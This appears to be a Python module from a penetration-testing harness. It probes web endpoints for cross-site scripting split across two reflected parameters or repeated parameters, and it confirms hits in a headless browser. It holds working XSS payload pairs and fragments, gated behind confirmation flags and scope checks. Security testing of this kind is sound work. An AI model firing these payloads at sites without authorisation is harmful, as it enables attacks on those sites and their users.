#!/usr/bin/env python3
"""xss_multi.py - multi-reflection and HTTP parameter pollution XSS.

Some apps split one input across two reflections, or concatenate repeated
parameters. A single payload never fires; a pair or a repeated-parameter burst
does.

Config (--xss-multi multi.json):

{
  "confirm": true,
  "allow_payload": true,
  "browser": true,
  "endpoints": [
    {"path": "/search", "params": ["p", "q"]},
    {"path": "/search", "hpp_param": "p"}
  ]
}
"""
import json
import os
from typing import List
from urllib.parse import parse_qsl, urlencode, urljoin, urlparse, urlunparse

import requests

try:
    from modules._differential import probe_reachable, unreachable_report
except ImportError:  # direct execution from modules/
    from _differential import probe_reachable, unreachable_report

import scope as scope_mod

requests.packages.urllib3.disable_warnings()
FINDINGS = []
_SEEN = set()

PAIRS = [
    ("<svg 1='", "'onload=alert(1)>"),
    ("<svg/1='", "'onload=alert(1)>"),
    ('<noscript><p title="', '</noscript><img src=x onerror=alert(1)>">'),
    ("<math><mtext><table><mglyph><style>", "<img src=x onerror=alert(1)>"),
]
HPP_FRAGMENTS = [
    "<script/", "/src=data:", ",alert(1)>",
    "<img src=x onerror=", "alert(1)>",
    "<svg onload=", "alert(1)>",
]


def finding(severity, title, url, detail="", evidence="", confidence="candidate"):
    key = (title, url)
    if key in _SEEN:
        return None
    _SEEN.add(key)
    f = {"module": "xss_multi", "severity": severity, "title": title,
         "url": url, "detail": detail, "evidence": (evidence or "")[:400],
         "confidence": confidence}
    FINDINGS.append(f)
    print(f"\033[1;31m[{severity}]\033[0m {title} :: {detail}", flush=True)
    return f


def _base_url(base, endpoint):
    path = str(endpoint.get("path") or "/")
    return path if path.startswith(("http://", "https://")) else urljoin(base, path)


def _query(url, pairs):
    parsed = urlparse(url)
    query = list(parse_qsl(parsed.query, keep_blank_values=True)) + list(pairs)
    return urlunparse(parsed._replace(query=urlencode(query)))


def _browser_dialog(url, targets):
    if os.environ.get("HARNESS_NO_BROWSER") == "1":
        return None
    try:
        from playwright.sync_api import sync_playwright
    except Exception:  # noqa: BLE001
        return None
    scope = scope_mod.current_scope() if hasattr(scope_mod, "current_scope") else None
    hosts = {(urlparse(t).hostname or "").lower() for t in targets}
    seen = []

    def allowed(candidate):
        if scope is not None:
            try:
                return scope.permits_url(candidate)
            except Exception:  # noqa: BLE001
                return False
        return (urlparse(candidate).hostname or "").lower() in hosts

    launch = {"headless": True,
              "args": ["--no-sandbox", "--disable-dev-shm-usage"]}
    chrome = os.environ.get("CHROME_PATH") or "/usr/bin/google-chrome"
    if os.path.exists(chrome):
        launch["executable_path"] = chrome
    with sync_playwright() as p:
        browser = p.chromium.launch(**launch)
        context = browser.new_context(ignore_https_errors=True)
        page = context.new_page()
        page.route("**/*", lambda route: (
            route.continue_() if route.request.url.startswith(("data:", "about:"))
            or allowed(route.request.url) else route.abort()))

        def on_dialog(dialog):
            seen.append(dialog.message or "dialog")
            dialog.dismiss()

        page.on("dialog", on_dialog)
        try:
            page.goto(url, wait_until="load", timeout=15000)
            page.wait_for_timeout(900)
        except Exception:  # noqa: BLE001
            pass
        finally:
            context.close()
            browser.close()
    return bool(seen)


def run(targets: List[str], xss_multi: str = None, auth_token: str = None):
    if not xss_multi:
        print("[SKIP] xss_multi: no --xss-multi config", flush=True)
        return []
    try:
        cfg = json.load(open(xss_multi))
    except Exception as exc:  # noqa: BLE001
        print(f"[ERROR] xss_multi: cannot read config: {exc}", flush=True)
        return []
    if cfg.get("confirm") is not True or cfg.get("allow_payload") is not True:
        print("[REFUSE] xss_multi: confirm and allow_payload must be true",
              flush=True)
        return []
    endpoints = cfg.get("endpoints") or []
    if not endpoints:
        print("[REFUSE] xss_multi: endpoints list is required", flush=True)
        return []
    browser = cfg.get("browser") is not False

    session = requests.Session()
    session.headers.update({"User-Agent": "Mozilla/5.0 (Pentest; RedTeam/1.0)"})
    if auth_token:
        session.headers["Authorization"] = f"Bearer {auth_token}"

    for base in targets:
        ok, why = probe_reachable(session, base)
        if not ok:
            unreachable_report(__name__, base, why)
            continue
        for endpoint in endpoints:
            url = _base_url(base, endpoint)
            params = endpoint.get("params") or ["p", "q"]
            hpp_param = endpoint.get("hpp_param")
            attempts = []
            if hpp_param:
                fragments = endpoint.get("fragments") or HPP_FRAGMENTS
                attempts.append(("HPP", [(hpp_param, f) for f in fragments],
                                 fragments))
            else:
                for pair in endpoint.get("pairs") or PAIRS:
                    if len(pair) != len(params):
                        continue
                    attempts.append(("multi", list(zip(params, pair)), pair))

            for label, pairs, needles in attempts:
                target_url = _query(url, pairs)
                try:
                    resp = session.get(target_url, timeout=15, verify=False)
                except Exception:  # noqa: BLE001
                    continue
                text = resp.text or ""
                if not all(needle in text for needle in needles):
                    continue
                dialog = _browser_dialog(target_url, targets) if browser else None
                if dialog:
                    finding(
                        "HIGH",
                        f"{label}-reflection XSS (browser-confirmed)",
                        target_url,
                        "all fragments reflected and the combined vector "
                        f"executed ({dialog})",
                        text[:350], confidence="confirmed")
                else:
                    finding(
                        "MEDIUM",
                        f"{label}-reflection XSS candidate",
                        target_url,
                        "all fragments reflected; browser did not confirm",
                        text[:350], confidence="candidate")
    return FINDINGS


if __name__ == "__main__":
    import sys
    print(run(sys.argv[1:]))
